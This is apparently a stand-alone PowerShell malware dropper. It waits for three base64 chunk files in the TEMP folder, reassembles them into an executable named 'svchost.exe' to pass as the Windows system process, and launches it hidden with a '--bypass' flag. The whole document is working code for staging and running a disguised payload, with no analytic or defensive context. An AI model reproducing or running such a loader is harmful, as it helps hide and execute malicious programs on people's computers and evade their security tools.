$f0 = Join-Path $env:TEMP "svchost.exe_0.b64"
$f1 = Join-Path $env:TEMP "svchost.exe_1.b64"
$f2 = Join-Path $env:TEMP "svchost.exe_2.b64"
while (-not ((Test-Path $f0) -and (Test-Path $f1) -and (Test-Path $f2))) { Start-Sleep 2 }
$raw = (Get-Content $f0 -Raw) + (Get-Content $f1 -Raw) + (Get-Content $f2 -Raw)
$bytes = [Convert]::FromBase64String($raw)
$out = "$env:TEMP\svchost.exe"
[IO.File]::WriteAllBytes($out, $bytes)
Start-Process $out "--bypass" -WindowStyle Hidden